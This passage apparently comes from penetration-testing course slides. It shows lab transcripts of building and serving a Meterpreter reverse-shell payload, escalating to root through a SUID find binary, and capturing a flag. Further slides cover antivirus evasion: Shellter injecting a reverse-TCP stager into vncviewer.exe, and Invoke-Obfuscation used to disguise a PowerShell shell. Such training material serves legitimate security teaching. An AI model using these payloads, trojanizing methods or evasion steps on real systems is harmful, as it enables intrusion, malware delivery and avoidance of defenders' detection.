LHOST=192.153.25.2 LPORT=5555 \
-f elf -o /tmp/meter
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 130 bytes
Final size of elf file: 250 bytes
Saved as: /tmp/meter

root@INE:~# python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
^C
Keyboard interrupt received, exiting.

root@INE:~# cd /tmp && python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
192.153.25.4 - - [25/Nov/2026 15:29:50] "GET /meter HTTP/1.1" 200 -
```

## PAGE 47

**[1]**

```text
msf6 exploit(multi/handler) > sessions

Active sessions
===============

 Id  Name         Type                      Information                          Connection
 --  ----         ----                      -----------                          ----------
 2                meterpreter x64/linux     www-data @ target2.ine.local         192.153.25.2:5555 -> 192.153.25.4:49484 (192.153.25.4)

msf6 exploit(multi/handler) > sessions 2
[*] Starting interaction with 2...

meterpreter > ls
Listing: /var/www/html/site-uploads
===================================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100744/rwxr--r--  29    fil   2026-11-25 14:57:29 +0530  shell.php

meterpreter > find / -type f -perm -4000 2>/dev/null
[-] Unknown command: find. Run the help command for more details.
meterpreter > shell
Process 372 created.
Channel 1 created.
find / -type f -perm -4000 2>/dev/null
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/find
/usr/bin/mount
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/umount
```

**[2]**

```text
/usr/bin/find . -exec /bin/sh -p \; -quit
id
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
cat /root/flag.txt
cat: /root/flag.txt: No such file or directory
cd /root
ls
flag4.txt
cat flag4.txt
FLAG4{6683d37e686a41619603669a1e1854bb}
```

## PAGE 48

**[1]**

Defense Evasion

Defense Evasion consists of techniques that adversaries use to avoid detection throughout their compromise. Techniques used for defense evasion include uninstalling/disabling security software or obfuscating/encrypting data and scripts. Adversaries also leverage and abuse trusted processes to hide and masquerade their malware. — MITRE

**[2]**

AV Detection Methods

AV software will typically utilize signature, heuristic and behaviour based detection.

1. Signature based detection - An AV signature is a unique sequence of bytes that uniquely identifies malware. As a result, you will have to ensure that your obfuscated exploit or payload doesn't match any known signature in the AV database.
   We can bypass signature-based detection by modifying the malware's byte sequence, therefore changing the signature.
2. Heuristic-based detection - Relies on rules or decisions to determine whether a binary is malicious. It also looks for specific patterns within the code or program calls.
3. Behavior based detection - Relies on identifying malware by monitoring it's behavior. (Used for newer strains of malware)

## PAGE 49

**[1]**

AV Evasion Techniques

On-disk Evasion Techniques

- Obfuscation - Obfuscation refers to the process of concealing something important, valuable, or critical. Obfuscation reorganizes code in order to make it harder to analyze or RE.
- Encoding - Encoding data is a process involving changing data into a new format using a scheme. Encoding is a reversible process; data can be encoded to a new format and decoded to its original format.
- Packing - Generate executable with new binary structure with a smaller size and therefore provides the payload with a new signature.
- Crypters - Encrypts code or payloads and decrypts the encrypted code in memory. The decryption key/function is usually stored in a stub.

**[2]**

AV Evasion Techniques

In-Memory Evasion Techniques

- Focuses on manipulation of memory and does not write files to disk.
- Injects payload into a process by leveraging various Windows APIs.
- Payload is then executed in memory in a separate thread.

## PAGE 50

**[1]**

Shellter

- Shellter is a dynamic shellcode injection tool, and the first truly dynamic PE infector ever created.
- It can be used in order to inject shellcode into native Windows applications (currently 32-bit applications only).
- The shellcode can be something yours or something generated through a framework, such as Metasploit.
- Shellter takes advantage of the original structure of the PE file and doesn't apply any modification such as changing memory access permissions in sections (unless the user wants), adding an extra section with RWE access, and whatever would look dodgy under an AV scan.

**[2]**

```text
> $ sudo apt-get install shellter -y
Reading package lists... Done
Building dependency tree... Done
Reading state information... Done
shellter is already the newest version (7.2-0kali2).
The following packages were automatically installed and are no longer required:
  gconf-service gconf2-common libb2-1 libgconf-2-4 librsync2
Use 'sudo apt autoremove' to remove them.
0 upgraded, 0 newly installed, 0 to remove and 205 not upgraded.
```

**[3]**

```text
kali@kali ~
> $ sudo dpkg --add-architecture i386
```

**[4]**

```text
> $ sudo apt-get install wine32
```

## PAGE 51

**[1]**

```text
kali@kali:/usr/share/windows-resources/shellter

> $ cd /usr/share/windows-resources/shellter

kali@kali /usr/share/windows-resources/shellter [17:45:10]
> $ ls -al
total 696
drwxr-xr-x 4 root root   4096 Jan 25 16:30 .
drwxr-xr-x 1 root root   4096 Jan 24 14:06 ..
-rw-r--r-- 1 root root     64 Feb 19  2020 Executable_SHA-256.txt
drwxr-xr-x 2 root root   4096 Sep 30 20:28 shellcode_samples
drwxr-xr-x 2 root root   4096 Jan 25 16:33 Shellter_Backups
-rw-r--r-- 1 root root 691712 Feb 19  2020 shellter.exe

kali@kali /usr/share/windows-resources/shellter [17:45:12]
> $ sudo wine shellter.exe
```

[Shellter ASCII banner]

```text
www.ShellterProject.com                        v7.2
Wine Mode
Choose Operation Mode - Auto/Manual (A/M/H): A
```

## PAGE 52

**[1]**

```text
> $ pwd
/usr/share/windows-resources/shellter

kali@kali /usr/share/windows-resources/shellter
> $ ls
Executable_SHA-256.txt  shellcode_samples  Shellter_Backups  shellter.exe

kali@kali /usr/share/windows-resources/shellter
> $ sudo wine shellter.exe
```

[Shellter ASCII banner]

```text
www.ShellterProject.com                        v7.2
Wine Mode
Choose Operation Mode - Auto/Manual (A/M/H): A
PE Target: /home/kali/Desktop/AVBypass/vncviewer.exe
***********************
* Backup *
***********************
Backup: Shellter_Backups\vncviewer.exe
```

## PAGE 53

**[1]**

```text
sudo wine shellter.exe

****************************
* First Stage Filtering *
****************************
Filtering Time Approx: 0.000467 mins.
Enable Stealth Mode? (Y/N/H): y
************
* Payloads *
************
[1] Meterpreter_Reverse_TCP [stager]
[2] Meterpreter_Reverse_HTTP [stager]
[3] Meterpreter_Reverse_HTTPS [stager]
[4] Meterpreter_Bind_TCP [stager]
[5] Shell_Reverse_TCP [stager]
[6] Shell_Bind_TCP [stager]
[7] WinExec
Use a listed payload or custom? (L/C/H): L
Select payload by index: 1
****************************
* meterpreter_reverse_tcp *
****************************
SET LHOST: 10.10.10.10
SET LPORT:
```

The capture ends at the `SET LPORT:` prompt.

**[2]**

Left pane — `msfconsole`:

```text
=[ metasploit v6.1.27-dev-                                 ]
+ -- --=[ 2194 exploits - 1162 auxiliary - 400 post        ]
+ -- --=[ 600 payloads - 45 encoders - 10 nops             ]
+ -- --=[ 9 evasion                                        ]

Metasploit tip: Display the Framework log using the log command, learn more with help log
msf6 > use multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.10.10.10
LHOST => 10.10.10.10
msf6 exploit(multi/handler) > set LPORT 1234
LPORT => 1234
msf6 exploit(multi/handler) > run
[*] Started reverse TCP handler on 10.10.10.10:1234
[*] Sending stage (175174 bytes) to 10.10.10.7
[*] Meterpreter session 1 opened (10.10.10.10:1234 -> 10.10.10.7:49243) at 2022-01-25 17:56:57 -0500

meterpreter > sysinfo
Computer        : WIN7-PC
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x86/windows
meterpreter > getuid
Server username: Win7-PC\Win7
meterpreter >
```

Right pane — payload hosting:

```text
kali@kali ~/Desktop/AVBypass
> python -m http.server 80
[sudo] password for kali:
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.10.10.7 - - [25/Jan/2022 17:56:07] "GET / HTTP/1.1" 200 -
10.10.10.7 - - [25/Jan/2022 17:56:09] "GET /vncviewer.exe HTTP/1.1" 200 -
```

## PAGE 54

**[1]**

Obfuscation

- Obfuscation refers to the process of concealing something important, valuable, or critical. Obfuscation reorganizes code in order to make it harder to analyze or RE.
- As a penetration tester, you will find yourself working with PowerShell code frequently. Most AV solutions will immediately flag malicious PowerShell code, as a result, you must be able to obfuscate/encode your PowerShell code and scripts in order to avoid detection.

**[2]**

Invoke-Obfuscation

- Invoke-Obfuscation is an open source PowerShell v2.0+ compatible PowerShell command and script obfuscator.

GitHub Repo: `https://github.com/danielbohannon/Invoke-Obfuscation`

## PAGE 55

**[1]**

```text
PS /home/kali/Desktop/AVBypass> cd ./Invoke-Obfuscation/
PS /home/kali/Desktop/AVBypass/Invoke-Obfuscation> dir

    Directory: /home/kali/Desktop/AVBypass/Invoke-Obfuscation

Mode    LastWriteTime        Length Name
----    -------------        ------ ----
------  1/25/2022  6:54 PM  131795 Invoke-Obfuscation.ps1
------  1/25/2022  6:54 PM    2260 Invoke-Obfuscation.psd1
------  1/25/2022  6:54 PM    4815 Invoke-Obfuscation.psm1
------  1/25/2022  6:54 PM   11350 LICENSE
------  1/25/2022  6:54 PM   40532 Out-CompressedCommand.ps1
------  1/25/2022  6:54 PM   46942 Out-EncodedAsciiCommand.ps1
------  1/25/2022  6:54 PM   51028 Out-EncodedBinaryCommand.ps1
------  1/25/2022  6:54 PM   49484 Out-EncodedBXORCommand.ps1
------  1/25/2022  6:54 PM   49340 Out-EncodedHexCommand.ps1
------  1/25/2022  6:54 PM   48866 Out-EncodedOctalCommand.ps1
------  1/25/2022  6:54 PM   51672 Out-EncodedSpecialCharOnlyCommand.ps1
------  1/25/2022  6:54 PM   62620 Out-EncodedWhitespaceCommand.ps1
------  1/25/2022  6:54 PM  258616 Out-ObfuscatedAst.ps1
------  1/25/2022  6:54 PM  100300 Out-ObfuscatedStringCommand.ps1
------  1/25/2022  6:54 PM  213452 Out-ObfuscatedTokenCommand.ps1
------  1/25/2022  6:54 PM  195774 Out-PowerShellLauncher.ps1
------  1/25/2022  6:54 PM   50590 Out-SecureStringCommand.ps1
------  1/25/2022  6:54 PM    8326 README.md

PS /home/kali/Desktop/AVBypass/Invoke-Obfuscation> Import-Module ./Invoke-Obfuscation.psd1
PS /home/kali/Desktop/AVBypass/Invoke-Obfuscation> cd ..
PS /home/kali/Desktop/AVBypass>
```

The `Mode`/`Length` columns are spread far to the right in the capture; rows are re-joined here.

**[2]**

```text
PS /home/kali/Desktop/AVBypass> Invoke-Obfuscation
```

**[3]**

```text
Invoke-Obfuscation> SET SCRIPTPATH /home/kali/Desktop/AVBypass/shell.ps1
Successfully set ScriptPath:
/home/kali/Desktop/AVBypass/shell.ps1

Choose one of the below options:

[*] TOKEN       Obfuscate PowerShell command Tokens
[*] AST         Obfuscate PowerShell Ast nodes (PS3.0+)
[*] STRING      Obfuscate entire command as a String
[*] ENCODING    Obfuscate entire command via Encoding
[*] COMPRESS    Convert entire command to one-liner and Compress
[*] LAUNCHER    Obfuscate command args w/Launcher techniques (run once at end)
```


## PAGE 56

**[1]**

```text
Choose one of the below options:

[*] TOKEN       Obfuscate PowerShell command Tokens
[*] AST         Obfuscate PowerShell Ast nodes (PS3.0+)
[*] STRING      Obfuscate entire command as a String
[*] ENCODING    Obfuscate entire command via Encoding
[*] COMPRESS    Convert entire command to one-liner and Compress
[*] LAUNCHER    Obfuscate command args w/Launcher techniques (run once at end)

Invoke-Obfuscation> AST

Choose one of the below AST options:

[*] AST\NamedAttributeArgumentAst   Obfuscate NamedAttributeArgumentAst nodes
[*] AST\ParamBlockAst               Obfuscate ParamBlockAst nodes
[*] AST\ScriptBlockAst              Obfuscate ScriptBlockAst nodes
[*] AST\AttributeAst                Obfuscate AttributeAst nodes
[*] AST\BinaryExpressionAst         Obfuscate BinaryExpressionAst nodes
[*] AST\HashtableAst                Obfuscate HashtableAst nodes
[*] AST\CommandAst                  Obfuscate CommandAst nodes
[*] AST\AssignmentStatementAst      Obfuscate AssignmentStatementAst nodes
[*] AST\TypeExpressionAst           Obfuscate TypeExpressionAst nodes
[*] AST\TypeConstraintAst           Obfuscate TypeConstraintAst nodes
[*] AST\ALL                         Select All choices from above

Invoke-Obfuscation\AST>
```
